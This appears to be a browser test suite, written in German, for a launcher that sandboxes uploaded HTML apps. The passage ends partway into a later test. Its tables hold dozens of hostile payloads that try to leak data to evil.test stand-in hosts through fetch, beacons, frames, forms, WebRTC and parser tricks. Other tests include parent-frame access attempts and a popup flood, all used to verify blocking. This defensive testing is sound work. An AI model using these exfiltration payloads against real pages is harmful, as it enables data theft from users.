/* App-Launcher im echten Browser prüfen: node tests/launcher.browser.js [Ordner für Bilder] [Teil des Namens einer Prüfung]
   Braucht Playwright mit Chromium. Alle Teile laufen gleichzeitig, jeder mit eigenem Speicher.
   Fremde Server gibt es nur scheinbar: Jeder Name unter evil.test führt zu einem Lauscher auf diesem Rechner. */
const {chromium} = require("playwright"), assert = require("node:assert/strict"), dgram = require("node:dgram"), fs = require("node:fs"), net = require("node:net"), path = require("node:path"), {serve, broker, grip} = require("./laden.js");
const shots = process.argv[2];
const unnamed = text => text.replaceAll("Würfeln", "").replaceAll("Rauswurf", ""); // Die Spielnamen bleiben auch auf Russisch deutsch
const wait = ms => new Promise(done => setTimeout(done, ms));
async function until(test, what, ms = 12000) { for (const end = Date.now() + ms; Date.now() < end; await wait(50)) { const v = await test(); if (v) return v; } throw new Error(`Zeit abgelaufen: ${what}`); }

/* Was eine bösartige Datei versuchen kann, um Daten hinauszubekommen. Jeder Weg ruft seinen eigenen Namen auf. */
const at = n => `https://${n}.evil.test/x?geheim=1`, js = s => `<script>${s}</script>`;
const get = n => `fetch("${at(n)}",{mode:"no-cors"}).catch(()=>{})`;
const framed = s => js(`{const f=document.createElement("iframe");f.srcdoc=${JSON.stringify(`<script>${s}</script>`).replace(/<\//g, "<\\/")};document.documentElement.append(f)}`);
const STAYING = { // Laufen gemeinsam in einer Datei
  fetch: n => js(get(n)), xhr: n => js(`{const x=new XMLHttpRequest;x.open("GET","${at(n)}");x.send()}`), beacon: n => js(`navigator.sendBeacon("${at(n)}","g")`),
  ws: n => js(`new WebSocket("wss://${n}.evil.test/")`), events: n => js(`new EventSource("${at(n)}")`), transport: n => js(`try{new WebTransport("https://${n}.evil.test:443/")}catch(e){}`),
  img: n => `<img src="${at(n)}">`, svg: n => `<svg><image href="${at(n)}" width="9" height="9"/></svg>`, video: n => `<video src="${at(n)}" autoplay muted></video>`,
  css: n => `<link rel="stylesheet" href="${at(n)}">`, cssimport: n => `<style>@import "${at(n)}";</style>`, background: n => `<div style="background:url(${at(n)})">x</div>`, font: n => `<style>@font-face{font-family:q;src:url(${at(n)})}p{font-family:q}</style><p>Text</p>`,
  script: n => `<script src="${at(n)}"></script>`, module: n => js(`import("${at(n)}").catch(()=>{})`), worker: n => js(`new Worker(URL.createObjectURL(new Blob([${JSON.stringify(get(n))}])))`),
  iframe: n => `<iframe src="${at(n)}"></iframe>`, object: n => `<object data="${at(n)}"></object>`, embed: n => `<embed src="${at(n)}">`,
  prefetch: n => `<link rel="prefetch" href="${at(n)}">`, preload: n => `<link rel="preload" as="image" href="${at(n)}">`, modulepreload: n => `<link rel="modulepreload" href="${at(n)}">`, rules: n => `<script type="speculationrules">{"prefetch":[{"urls":["${at(n)}"],"eagerness":"immediate"}]}</script>`,
  srcdoc: n => framed(get(n)), blobframe: n => js(`{const f=document.createElement("iframe");f.src=URL.createObjectURL(new Blob([${JSON.stringify(`<script>${get(n)}</script>`).replace(/<\//g, "<\\/")}],{type:"text/html"}));document.documentElement.append(f)}`),
  dataframe: n => js(`{const f=document.createElement("iframe");f.src="data:text/html,"+encodeURIComponent(${JSON.stringify(`<script>${get(n)}</script>`).replace(/<\//g, "<\\/")});document.documentElement.append(f)}`),
  popup: n => js(`window.open("${at(n)}")`), ping: n => `<a id="p" href="#x" ping="${at(n)}">x</a>` + js(`p.click()`), blankform: n => `<form id="b" target="_blank" action="${at(n)}"></form>` + js(`b.submit()`),
  top: n => js(`try{top.location="${at(n)}"}catch(e){}`), hull: n => js(`try{parent.location="${at(n)}"}catch(e){}`), download: n => js(`{const a=document.createElement("a");a.href="${at(n)}";a.download="x";a.click()}`),
};
const LEAVING = { // Verlassen den Rahmen, deshalb je eine Datei
  form: n => `<form id="f" method="post" action="${at(n)}"></form>` + js(`f.submit()`),
  location: n => js(`location.href="${at(n)}"`), refresh: n => `<meta http-equiv="refresh" content="0;url=${at(n)}">`, nativelink: n => `<a id="a" href="${at(n)}">x</a>` + js(`a.addEventListener("click",e=>e.stopPropagation());a.click()`),
  todata: n => js(`location.href="data:text/html,"+encodeURIComponent(${JSON.stringify(`<script>${get(n)}</script>`).replace(/<\//g, "<\\/")})`), toblob: n => js(`location.href=URL.createObjectURL(new Blob([${JSON.stringify(`<script>${get(n)}</script>`).replace(/<\//g, "<\\/")}],{type:"text/html"}))`),
  // Ein Browser beendet diesen „Kommentar“ sofort. Sein Skript liefe vor unserem Schutz, wenn der erst danach eingesetzt würde.
  comment: n => `<!--><script>${get(n)}</script>--><!doctype html><p>x</p>`,
};
const rtc = port => `try{const p=new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:${port}"}]});p.createDataChannel("a");p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}`;
const PEERS = { // WebRTC ohne Freigabe, auch über Umwege
  direkt: s => js(s), rahmen: s => framed(s), markup: s => `<iframe srcdoc="${`<script>${s}</script>`.replace(/"/g, "&quot;")}"></iframe>`, schatten: s => `<div id="h"></div>` + js(`{const f=document.createElement("iframe");f.srcdoc=${JSON.stringify(`<script>${s}</script>`).replace(/<\//g, "<\\/")};h.attachShadow({mode:"closed"}).append(f)}`),
  template: s => `<div><template shadowrootmode="closed"><iframe srcdoc="${`<script>${s}</script>`.replace(/"/g, "&quot;")}"></iframe></template></div>`, adresse: s => js(`{const f=document.createElement("iframe");f.src="javascript:"+encodeURIComponent(${JSON.stringify(s)});document.documentElement.append(f)}`),
  getarnt: s => js(`{const f=document.createElement("iframe");f.src=" java\\nscript:"+encodeURIComponent(${JSON.stringify(s)});document.documentElement.append(f)}`),
  leer: s => `<iframe id="q"></iframe>` + js(`try{window.RTCPeerConnection=q.contentWindow.RTCPeerConnection}catch(e){};setTimeout(()=>{${s}},100)`), kommentar: s => `<!--><script>${s}</script>--><!doctype html><p>x</p>`,
};

(async () => {
  const {server, asked, url} = await serve();
  const caught = new Set(), trap = net.createServer(c => { c.on("data", d => { for (const m of d.toString("latin1").matchAll(/([a-z]+)\.evil\.test/g)) caught.add(m[1]); c.destroy(); }); c.on("error", () => {}); });
  await new Promise(done => trap.listen(0, "127.0.0.1", done));
  const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => !/proxy/i.test(k)));
  const browser = await chromium.launch({env, args: ["--disable-features=WebRtcHideLocalIpsWithMdns", `--host-resolver-rules=MAP *.evil.test 127.0.0.1:${trap.address().port}`]}), problems = [];

  async function device(more = {}, init) {
    const context = await browser.newContext({viewport: {width: 390, height: 745}, hasTouch: true, ...more}), page = await context.newPage();
    page.setDefaultTimeout(15000); page.on("pageerror", e => problems.push(e.message)); if (init) await page.addInitScript(init); await page.goto(url);
    return page;
  }
  const appOf = page => page.frameLocator("#frame iframe").frameLocator("iframe");
  const pick = (page, name, html) => page.setInputFiles("#file", {name, mimeType: "text/html", buffer: Buffer.from(html)});
  const load = async (page, html, name = "probe.html") => { await pick(page, name, html); await page.locator("#frame.ready").waitFor(); return appOf(page); };
  const home = async page => { await grip(page); await page.click("#menu-home"); await page.locator("#home").waitFor(); };
  const yes = async page => { await wait(550); await page.locator("#ask-yes:visible,#ask-go:visible").click(); };
  const restart = page => page.locator("#ask[open] #ask-title", {hasText: "App neu starten?"}).waitFor();
  const shot = async (page, name) => { if (shots) await page.screenshot({path: path.join(shots, `${name}.png`)}); };
  const GERMAN = /[äöüßÄÖÜ„]|(?<![A-Za-z])(?:der|die|das|und|ist|mit|von|für|dein|deine|Spiel|Spieler|Regeln|Allein|Zusammen|Level|Punkte|Abbrechen|Weiter|Neu)(?![A-Za-z])/;
  /* Holt ein Spiel wie jemand, der gerade erst anfängt: Auf der leeren Startseite geht es mit einem Tipp gleich los, sonst steckt es hinter dem Plus. */
  const start = async (page, name) => { await page.locator("#offers .standard", {hasText: name}).click(); await page.locator("#frame.ready").waitFor(); return appOf(page); };
  const add = async (page, name) => {
    if (!name) return; await page.locator("#first:visible,#apps .add:visible").waitFor(); if (await page.locator("#first").isVisible()) { await start(page, name); return home(page); }
    await page.click("#apps .add"); await page.locator("#add-dialog[open] .standard", {has: page.locator("b", {hasText: name})}).click(); await page.locator("#add-dialog").waitFor({state: "hidden"});
  };
  /* Zieht mit dem Finger von (x, y) um „far“ Pixel nach unten. hold: so lange bleibt er vor dem Loslassen liegen */
  async function swipe(page, x, y, far, hold = 0) {
    const cdp = await page.context().newCDPSession(page), send = (type, at) => cdp.send("Input.dispatchTouchEvent", {type, touchPoints: at === undefined ? [] : [{x, y: at}]});
    await send("touchStart", y); for (let i = 1; i <= 10; i++) { await wait(14); await send("touchMove", y + far * i / 10); } await wait(hold); await send("touchEnd"); await cdp.detach();
  }
  /* Zwei Geräte in je einer Sprache bis zur Anfrage an die Lobby */
  async function pair(game, ...langs) {
    const NAMES = {Sternreise: "Звёздный рейс", Wortgarten: "Сад слов", Blitzbirne: "Шустрая груша"}, office = broker(), [host, ben] = await Promise.all(langs.map(async lang => {
      const page = await device({locale: lang}); await office.attach(page.context());
      const app = await start(page, lang === "ru" ? NAMES[game] : game); await wait(600);
      for (const name of [/^(Weiter|Дальше)$/, /^(Los geht’s|Начать|Поехали)/]) { const b = app.getByRole("button", {name}); if (await b.count() && await b.first().isVisible()) { await b.first().click(); await wait(500); } }
      await app.locator("#multi-go").click(); await wait(400); return {page, app};
    }));
    await host.app.locator("#be-host").click(); await wait(400); await host.app.locator("#name").fill("Anna"); await host.app.locator("#create").click(); await until(async () => /^\d{4}$/.test((await host.app.locator("#lobby-code").textContent()).trim()), `${game}: Lobby offen`);
    const code = (await host.app.locator("#lobby-code").textContent()).trim(); await ben.app.locator("#be-guest").click(); await wait(400); await ben.app.locator("#name").fill("Ben"); await ben.app.locator("#code").fill(code); await ben.app.locator("#enter").click();
    return {office, host, ben, enter: () => host.app.getByRole("button", {name: "Zulassen"}).first().click({timeout: 15000})};
  }
  const doc = (body, head = "") => `<!doctype html><html lang="de"><head><meta name="viewport" content="width=device-width,initial-scale=1"><title>Probe</title>${head}</head><body>${body}</body></html>`;

  const parts = {
    async "Keine Leiste: Die App füllt den ganzen Bildschirm, der Griff führt zurück"() {
      const page = await device(); await page.evaluate(() => { window.strips = []; new MutationObserver(list => { for (const m of list) for (const e of m.addedNodes) if (e.className === "edge") strips.push([getComputedStyle(e).backgroundColor, e.offsetWidth, e.offsetHeight, e.getBoundingClientRect().top]); }).observe(document.body, {childList: true}); });
      const app = await load(page, doc(`<h1>Hallo</h1><script>document.body.append(innerWidth+"x"+innerHeight)</script>`, `<meta name="theme-color" content="#123456"><style>body{background:#fe8;margin:0}</style>`));
      await app.getByText("390x745").waitFor(); assert.equal(await page.locator("#bar").count(), 0);
      const top = () => page.evaluate(() => [document.querySelector("meta[name=theme-color]").content, getComputedStyle(document.body).backgroundColor, getComputedStyle(document.querySelector("#viewer")).backgroundColor]);
      await until(async () => (await top()).every(c => c === "rgb(255, 238, 136)"), "Statusleiste in der Farbe, die oben wirklich zu sehen ist"); assert.deepEqual(await page.evaluate(() => strips.at(-1)), ["rgb(255, 238, 136)", 390, 16, 0]); await shot(page, "griff-wach");
      await until(async () => !await page.locator(".edge").count(), "Streifen verschwindet");
      await until(async () => !await page.locator("#handle.awake").count(), "Griff wird schmal"); await wait(350); await shot(page, "griff");
      const bar = await page.locator("#handle i").boundingBox(); assert.ok(bar.width <= 6 && bar.x > 380, "schmaler Strich am Rand");
      assert.ok(await page.evaluate(() => { const h = document.querySelector("#handle"), r = () => { const b = h.getBoundingClientRect(); return document.elementFromPoint(b.right - 40, b.top + 38)?.closest("#handle"); }; h.classList.add("awake"); const wide = !!r(); h.classList.remove("awake"); return wide && !!r(); }), "Solange der Griff noch breit aussieht, trifft ihn auch der Finger"); await wait(350);
      await grip(page); assert.match(await page.textContent("#menu"), /Probe.*Kein Zugriff aufs Internet/s); await wait(250); await shot(page, "menue");
      await page.mouse.click(40, 600); assert.equal(await page.locator("#menu[open]").count(), 0, "Tippen daneben schließt das Menü");
      const b = await page.locator("#handle").boundingBox(); await page.mouse.move(b.x + 12, b.y + 38); await page.mouse.down(); await page.mouse.move(200, 400, {steps: 4}); await page.mouse.move(30, 560, {steps: 4}); await page.mouse.up();
      assert.equal(await page.locator("#menu[open]").count(), 0, "Ziehen öffnet kein Menü"); const c = await page.locator("#handle").boundingBox(); assert.ok(c.x < 5 && Math.abs(c.y + 38 - 560) < 4, "Griff links unten");
      await grip(page); await wait(250); await shot(page, "menue-links"); await page.click("#menu-home"); assert.ok(await page.locator("#home").isVisible());
      assert.equal(await page.locator('meta[name="theme-color"]').first().getAttribute("content"), "#f2f2f7"); assert.equal((await top())[1], "rgb(242, 242, 247)"); await page.reload(); await page.locator(".app", {hasText: "Probe"}).click(); await until(async () => (await page.locator("#handle").boundingBox())?.x < 1, "Griff bleibt links");
      await page.goBack(); await page.locator("#home").waitFor();
    },
    async "Öffnen: Das Symbol wartet in der Mitte, bis die App steht, beim zweiten Mal stimmt auch die Farbe von Anfang an"() {
      const page = await device(); await page.evaluate(() => { window.seen = []; const v = document.querySelector("#viewer"); new MutationObserver(() => { if (v.hidden) return; const i = v.querySelector("#splash .icon"); seen.push([getComputedStyle(v).backgroundColor, v.querySelector("#frame").className, i.getAnimations().length ? "fliegt" : "steht"]); }).observe(v, {attributes: true, attributeFilter: ["hidden"]}); });
      const app = await load(page, doc("<p>Da</p>", `<meta name="theme-color" content="#aa0000"><style>body{margin:0;background:#00aa55}</style>`)); await app.getByText("Da").waitFor(); await until(() => page.locator("#splash").evaluate(e => getComputedStyle(e).visibility === "hidden"), "Das Symbol macht Platz");
      await home(page); assert.equal(await page.locator("#splash .icon").count(), 0); await page.locator(".app", {hasText: "Probe"}).click(); await page.locator("#frame.ready").waitFor(); assert.deepEqual(await page.evaluate(() => seen), [["rgb(170, 0, 0)", "", "steht"], ["rgb(0, 170, 85)", "", "fliegt"]]);
      await home(page); await pick(page, "zwei.html", doc("<p>Zwei</p>")); await page.locator("#viewer").waitFor(); await page.goBack(); await page.locator("#home").waitFor(); await until(async () => await page.locator(".app", {hasText: "Probe"}).count() === 2, "Auch wer gleich zurückgeht, findet die neue App wieder");
    },
    async "Statusleiste: Farbe von Kopfzeile, Verlauf oder Vorgabe, auch nach einem Wechsel"() {
      const color = (head, body, want) => (async () => { const page = await device(), app = await load(page, doc(body, head)); const is = c => until(async () => await page.evaluate(() => getComputedStyle(document.body).backgroundColor) === c, `Farbe ${c}`); await is(want); return {app, is}; })();
      const [bar] = await Promise.all([color(`<style>body{margin:0;background:#eee}header{background:#0a5;padding:20px}.b header{background:#a05}</style>`, `<header>Kopf</header><button onclick="document.querySelector('header').style.background='#00f'">Wechsel</button>`, "rgb(0, 170, 85)"),
        color(`<style>body{background:linear-gradient(135deg,#667eea,#764ba2)}</style>`, "x", "rgb(102, 126, 234)"), color(`<meta name="theme-color" content="#112233"><style>body{background:linear-gradient(red,blue)}</style>`, "x", "rgb(17, 34, 51)"), color("", "x", "rgb(255, 255, 255)"),
        color(`<style>html{background:#123}#s{position:fixed;inset:0;z-index:-1;background:linear-gradient(#123,red)}</style>`, `<div id="s"></div>x`, "rgb(17, 34, 51)")]);
      await bar.app.getByText("Wechsel").click(); await bar.is("rgb(0, 0, 255)");
    },
    async "Speicher: bleibt erhalten, gilt je App, hat eine Grenze und übersteht das Neuladen der App"() {
      const page = await device(), html = doc(`<p id="o"></p><button id="n">Neu</button><script>localStorage.setItem("n",+(localStorage.n||0)+1);o.textContent="Start "+localStorage.n;n.onclick=()=>location.reload()</script>`);
      let app = await load(page, html); await app.getByText("Start 1").waitFor(); await app.locator("#n").click(); await app.getByText("Start 2").waitFor(); await grip(page); await page.click("#menu-reload"); await app.getByText("Start 3").waitFor();
      await home(page); await page.reload(); await page.locator(".app", {hasText: "Probe"}).click(); await app.getByText("Start 4").waitFor(); await home(page);
      app = await load(page, doc(`<p id="o"></p><script>let t="";try{for(let i=0;i<30;i++)localStorage.setItem("k"+i,"x".repeat(1e6))}catch(e){t=e.name}
        for(let i=0;i<300;i++)localStorage.setItem("z",String(i)); parent.parent.postMessage({viewer:"data",key:"y",value:"y".repeat(9e6)},"*"); o.textContent=t+" "+localStorage.length+" "+(localStorage.n||"leer")</script>`), "zwei.html");
      await app.getByText("QuotaExceededError 10 leer").waitFor(); await wait(300); await page.reload(); // 9 volle Einträge und z
      const kept = await page.evaluate(() => new Promise(ok => { const r = indexedDB.open("html-viewer"); r.onsuccess = () => { const q = r.result.transaction("data").objectStore("data"), a = q.getAll(); a.onsuccess = () => ok(a.result.map(o => [Object.keys(o).length, o.z, o.n])); }; }));
      assert.deepEqual(kept.sort(), [[1, undefined, "4"], [10, "299", undefined]].sort());
    },
    async "Bösartige Datei: Kein Weg führt ohne Erlaubnis ins Netz"() {
      const page = await device(), all = doc(Object.entries(STAYING).map(([n, f]) => f(n)).join("\n")), windows = []; page.context().on("page", p => windows.push(p.url()));
      await load(page, all);
      await Promise.all([wait(4000), ...Object.entries(LEAVING).map(async ([n, f]) => { const p = await device(); p.context().on("page", x => windows.push(x.url())); await pick(p, "x.html", f(n)); await wait(3500); assert.equal(p.url(), url); await p.context().close(); })]);
      assert.deepEqual([...caught], [], "Der Lauscher hat nichts gehört"); assert.deepEqual(windows, []); assert.equal(page.url(), url); assert.ok(await page.locator("#ask[open]").count(), "Der Launcher fragt nach"); await shot(page, "frage-boese");
      const open = await browser.newPage(); await open.route("**/offen", r => r.fulfill({body: all, contentType: "text/html"})); await open.goto(`${url}offen`).catch(() => {}); await until(() => caught.size >= 15, "Gegenprobe: ohne Launcher kommt fast alles an");
    },
    async "Bösartige Datei: keine direkte Verbindung zu anderen Geräten, auch nicht über Umwege"() {
      const run = async (html, open) => { const d = dgram.createSocket("udp4"); let hits = 0; d.on("message", () => hits++); await new Promise(done => d.bind(0, "127.0.0.1", done)); const p = await device(); if (open) await p.setContent(html(rtc(d.address().port))); else await pick(p, "x.html", html(rtc(d.address().port))); await wait(4000); d.close(); await p.context().close(); return hits; };
      const [control, ...hits] = await Promise.all([run(PEERS.direkt, true), ...Object.values(PEERS).map(h => run(h))]);
      assert.ok(control > 0, "Gegenprobe: ohne Schutz kommen Pakete an"); assert.deepEqual(Object.fromEntries(Object.keys(PEERS).map((k, i) => [k, hits[i]])), Object.fromEntries(Object.keys(PEERS).map(k => [k, 0])));
    },
    async "Bösartige Datei: kein Zugriff auf den Launcher, keine Endlosschleife, keine Fragenflut"() {
      const page = await device(), app = await load(page, doc(`<p id="o"></p><script>const t=[];for(const f of [()=>top.document.title,()=>parent.document.title,()=>top.indexedDB,()=>indexedDB.open("html-viewer"),()=>document.cookie="a=b;"+(document.cookie||[].x.y)])try{f();t.push("offen")}catch(e){t.push("zu")}o.textContent=t.join(" ");for(let i=0;i<5000;i++)window.open("https://a"+i+".evil.test/")</script>`));
      await app.getByText("zu zu zu zu zu").waitFor(); for (let i = 0; i < 2; i++) { await page.locator("#ask[open]").waitFor(); await page.click("#ask-no"); await wait(150); } await wait(400); assert.equal(await page.locator("#ask[open]").count(), 0, "Nach zwei Absagen ist Ruhe");
      await home(page); await pick(page, "schleife.html", doc(`<script>location.reload()</script>`)); await until(async () => /ständig neu geladen/.test(await page.textContent("#toast")), "Schleife beendet"); assert.ok(await page.locator("#home").isVisible());
      const t = Date.now(); await load(page, "<!--a-->".repeat(3000) + "<p>Da</p>", "kommentare.html"); await app.getByText("Da").waitFor(); assert.ok(Date.now() - t < 5000, "Viele Kommentare halten nichts auf");
    },
    async "Internet: fragt einmal je Adresse, merkt sich die Antwort und lässt nur Erlaubtes durch"() {
      const page = await device(), calls = []; await page.context().route(/example\.test/, r => { calls.push(new URL(r.request().url()).host); return r.fulfill({body: "Sonne", headers: {"access-control-allow-origin": "*"}}); });
      const html = doc(`<p id="o">…</p><script>const g=h=>fetch("https://"+h+"/w").then(r=>r.text(),()=>"gesperrt");Promise.all([g("api.example.test"),g("api.example.test")]).then(async a=>{o.textContent=a[0]+" / "+(a[0]==="Sonne"?await g("anders.example.test"):"-")})</script>`), app = await load(page, html);
      await app.getByText("gesperrt / -").waitFor(); await page.locator("#ask[open]").waitFor(); assert.deepEqual(await page.locator("#ask-list li").allTextContents(), ["api.example.test"]); await wait(300); await shot(page, "frage"); await page.click("#ask-no");
      await wait(200); await home(page); await page.locator(".app", {hasText: "Probe"}).click(); await app.getByText("gesperrt / -").waitFor(); await wait(900); assert.equal(await page.locator("#ask[open]").count(), 0, "keine zweite Frage"); assert.deepEqual(calls, []);
      await grip(page); assert.ok(await page.evaluate(async () => { const d = document.querySelector("#ask"); document.querySelector("#menu-net").click(); while (!d.open) await new Promise(requestAnimationFrame); document.querySelector("#ask-yes").click(); return d.open; }), "zu frühes Tippen zählt nicht"); await yes(page); await restart(page); await yes(page);
      await app.getByText("Sonne / gesperrt").waitFor(); assert.deepEqual([...new Set(calls)], ["api.example.test"]); await page.locator("#ask[open]").waitFor(); assert.deepEqual(await page.locator("#ask-list li").allTextContents(), ["anders.example.test"]); await page.click("#ask-no");
      await wait(200); await grip(page); assert.match(await page.textContent("#menu-info"), /^Internet: api\.example\.test$/); await page.click("#menu-home"); await page.click("#edit"); await page.locator(".app", {hasText: "Probe"}).click(); await wait(350); await shot(page, "details"); await page.click("#app-net"); await until(async () => await page.textContent("#app-web") === "Kein Zugriff aufs Internet", "Freigabe weg"); await page.click("#app-dialog [data-close]"); await page.click("#edit");
      calls.length = 0; await page.locator(".app", {hasText: "Probe"}).click(); await app.getByText("gesperrt / -").waitFor(); assert.deepEqual(calls, []);
    },
    async "Internet: Nach dem Erlauben läuft die App weiter, neu startet sie nur auf Wunsch"() {
      const page = await device(), calls = []; await page.context().route(/example\.test/, r => { calls.push(new URL(r.request().url()).host); return r.fulfill({body: "Sonne", headers: {"access-control-allow-origin": "*"}}); });
      const app = await load(page, doc(`<input id="i"><button id="a">A</button><button id="b">B</button><button id="c">C</button><p id="o"></p><script>const g=h=>fetch("https://"+h+".example.test/").then(r=>r.text(),()=>"gesperrt").then(t=>o.textContent=h+" "+t);for(const e of [a,b,c])e.onclick=()=>g(e.id)</script>`));
      await app.locator("#i").fill("Mein Text"); const kept = async what => { await wait(400); assert.equal(await app.locator("#i").inputValue(), "Mein Text", what); };
      for (const id of ["a", "b", "c"]) { // Auch nach zwei Mal „Später“ wird nach einer neuen Freigabe wieder gefragt
        await app.locator(`#${id}`).click(); await page.locator("#ask-list li", {hasText: `${id}.example.test`}).waitFor(); await yes(page); await restart(page); await kept("Erlauben lädt nicht neu"); if (id === "a") await shot(page, "frage-neustart");
        await page.click("#ask-no"); await kept("Später lädt nicht neu");
      }
      await app.locator("#a").click(); await app.getByText("a gesperrt").waitFor(); await wait(900); assert.equal(await page.locator("#ask[open]").count(), 0, "keine zweite Frage"); assert.deepEqual(calls, []); await kept("weiter dieselbe App");
      await grip(page); await page.click("#menu-reload"); await until(async () => await app.locator("#i").inputValue().catch(() => "Mein Text") === "", "neu geladen"); await app.locator("#a").click(); await app.getByText("a Sonne").waitFor(); assert.deepEqual(calls, ["a.example.test"]);
    },
    async "Links, Dateien, Standort und Zwischenablage gehen nur über die Rückfrage"() {
      const page = await device({geolocation: {latitude: 52.5, longitude: 13.4}, permissions: ["geolocation", "clipboard-read", "clipboard-write"], acceptDownloads: true}), opened = []; await page.context().route(/example\.test/, r => r.fulfill({body: "<script>document.title=String(window.opener)</script>", contentType: "text/html"})); page.context().on("page", p => opened.push(p));
      const app = await load(page, doc(`<p id="o"></p><a href="https://seite.example.test/a?b=1">Link</a><a href="#ziel">Sprung</a><button id="d">Sichern</button><button id="g">Ort</button><button id="z">Einfügen</button><button id="l">Weg</button><h2 id="ziel" style="margin-top:2000px">Ziel</h2>
        <script>const q=t=>o.textContent=t;d.onclick=()=>{const a=document.createElement("a"),u=URL.createObjectURL(new Blob(["a;b"],{type:"text/html"}));a.href=u;a.download="Liste\\u202Etxt.csv";a.click();URL.revokeObjectURL(u)};g.onclick=()=>navigator.geolocation.getCurrentPosition(p=>q("Ort "+p.coords.latitude),e=>q("Ort nein "+e.code));z.onclick=()=>navigator.clipboard.readText().then(t=>q("Text "+t),e=>q(e.name));l.onclick=()=>location.href="https://seite.example.test/weg"</script>`));
      await app.getByText("Link").click(); await page.locator("#ask[open]").waitFor(); assert.equal(await page.textContent("#ask-title"), "seite.example.test öffnen?"); assert.equal(opened.length, 0); await yes(page); await until(() => opened.length === 1, "neuer Tab"); await until(async () => (await opened[0].title()) === "null", "ohne Zugriff auf den Launcher"); await opened[0].close();
      await app.getByText("Sprung").click(); await until(() => app.locator("#ziel").evaluate(e => scrollY > 500 && location.hash === "#ziel"), "Sprungziel"); await app.locator("#o").evaluate(() => scrollTo(0, 0));
      await app.locator("#d").click(); await page.locator("#ask[open]").waitFor(); assert.match(await page.textContent("#ask-list"), /^Liste_txt\.csv \(1 KB\)$/); const [file] = await Promise.all([page.waitForEvent("download"), yes(page)]); assert.equal(file.suggestedFilename(), "Liste_txt.csv"); assert.equal(fs.readFileSync(await file.path(), "utf8"), "a;b");
      await wait(150); await app.locator("#g").click(); await page.locator("#ask[open]").waitFor(); await yes(page); await app.getByText("Ort 52.5").waitFor();
      await page.evaluate(() => navigator.clipboard.writeText("kopiert")); await wait(150); await app.locator("#z").click(); await page.locator("#ask[open]").waitFor(); await page.click("#ask-no"); await app.getByText("NotAllowedError").waitFor(); await wait(150); await app.locator("#z").click(); await page.locator("#ask[open]").waitFor(); await yes(page); await app.getByText("Text kopiert").waitFor();
      await wait(150); await app.locator("#l").click(); await page.locator("#ask[open]").waitFor(); assert.match(await page.textContent("#ask-list"), /^https:\/\/seite\.example\.test\//); await page.click("#ask-no"); await app.locator("#l").waitFor(); assert.equal(page.url(), url);
    },
    async "Startseite: Ein Tipp auf ein Spiel lädt und startet es, was noch fehlt, steht darunter"() {
      const page = await device({locale: "de-DE"}), app = appOf(page), cards = () => page.locator("#offers .standard b").allTextContents(), tiles = () => page.locator(".app:not(.add) .name").allTextContents(), card = page.locator("#offers .sternreise"), info = card.locator("span span"), busy = () => card.evaluate(e => e.classList.contains("busy") && +e.style.getPropertyValue("--done"));
      await page.locator("#more").waitFor(); assert.deepEqual(await cards(), ["Wortgarten", "Sternreise", "Blitzbirne", "Quatschkopf", "Würfeln", "Rauswurf", "Um die Ecke"]); assert.equal(await page.textContent("#more-title"), "Worauf hast du Lust?"); assert.ok(await page.locator("#edit").isHidden() && await page.locator("#more-hide").isHidden() && await page.locator("#first").isVisible()); await shot(page, "start");
      const text = await info.textContent(); await page.route(/sternreise\/level\.js/, r => r.abort()); await card.click(); await page.getByText("„Sternreise“ konnte nicht geladen werden").waitFor(); assert.equal(await busy(), false); assert.equal(await info.textContent(), text, "Ohne Netz bleibt die Karte, wie sie war");
      let open; const gate = new Promise(done => { open = done; }); await page.unrouteAll(); await page.route(/sternreise\/level\.js/, async r => { await gate; await r.continue(); }); await card.click(); await until(async () => await busy() > .8, "Der Ring füllt sich"); assert.ok(await busy() < 1); assert.equal(await info.textContent(), "Wird geladen …"); await shot(page, "start-laedt");
      open(); await app.locator("#solo-go").waitFor(); assert.deepEqual(await tiles(), [], "Es geht ohne Umweg über die Kacheln auf"); await home(page); await until(async () => (await tiles()).join() === "Sternreise", "Jetzt liegt es als Kachel da"); assert.match(await page.locator(".app img").getAttribute("src"), /^data:image\/svg/, "Das gezeichnete Symbol bleibt in jeder Größe scharf"); assert.deepEqual(await cards(), ["Wortgarten", "Blitzbirne", "Quatschkopf", "Würfeln", "Rauswurf", "Um die Ecke"]); assert.equal(await page.textContent("#more-title"), "Weitere Apps"); assert.equal(await page.locator(".app.fresh").count(), 0); assert.ok(await page.locator("#toast").isHidden(), "Der Hinweis zum Griff gehört nur ins Spiel"); await shot(page, "start-weitere");
      await add(page, "Blitzbirne"); assert.deepEqual(await tiles(), ["Sternreise", "Blitzbirne"], "Hinter dem Plus kommt es nur dazu"); assert.deepEqual(await page.locator(".app.fresh .name").allTextContents(), ["Blitzbirne"], "Blauer Punkt, bis es geöffnet wird"); await page.locator(".app", {hasText: "Blitzbirne"}).click(); await app.locator("#solo-go").waitFor(); await home(page); await until(async () => !await page.locator(".app.fresh").count(), "Punkt weg");
      await page.click("#more-hide"); assert.ok(await page.locator("#more").isHidden()); await page.reload(); await page.locator(".app", {hasText: "Sternreise"}).waitFor(); assert.ok(await page.locator("#more").isHidden(), "Ausgeblendet bleibt ausgeblendet"); await page.click("#apps .add"); await page.locator("#add-dialog[open]").waitFor(); assert.deepEqual(await page.locator("#standards .standard b").allTextContents(), ["Wortgarten", "Quatschkopf", "Würfeln", "Rauswurf", "Um die Ecke"], "Hinter dem Plus steht es noch"); await page.click("#add-dialog [data-close]");
      await page.click("#edit"); for (const [i, name] of ["Blitzbirne", "Sternreise"].entries()) { await page.locator(".app", {hasText: name}).click(); await page.click("#app-delete"); assert.equal(await page.textContent("#app-delete"), "Mit allen App-Daten entfernen?"); await page.click("#app-delete"); await page.locator("#app-dialog").waitFor({state: "hidden"}); if (!i) { await until(async () => (await tiles()).length === 1, "Kachel weg"); assert.ok(await page.locator("#more").isHidden(), "Was man entfernt, wird nicht gleich wieder angeboten"); } }
      await until(async () => (await cards()).length === 7 && await page.locator("#more").isVisible(), "Ohne Apps stehen wieder alle da");
      for (const width of [320, 390, 740]) { await page.setViewportSize({width, height: 568}); if (width === 390) await add(page, "Wortgarten"); assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth && document.querySelector("h1").offsetHeight < 45 && [...document.querySelectorAll(".standard span *")].every(e => e.scrollWidth <= e.offsetWidth + 1)), `Alles passt bei ${width}`); }
    },
    async "Von der eigenen Seite eines Spiels geht es zu allen Spielen, Münzen und Figur kommen einmal mit"() {
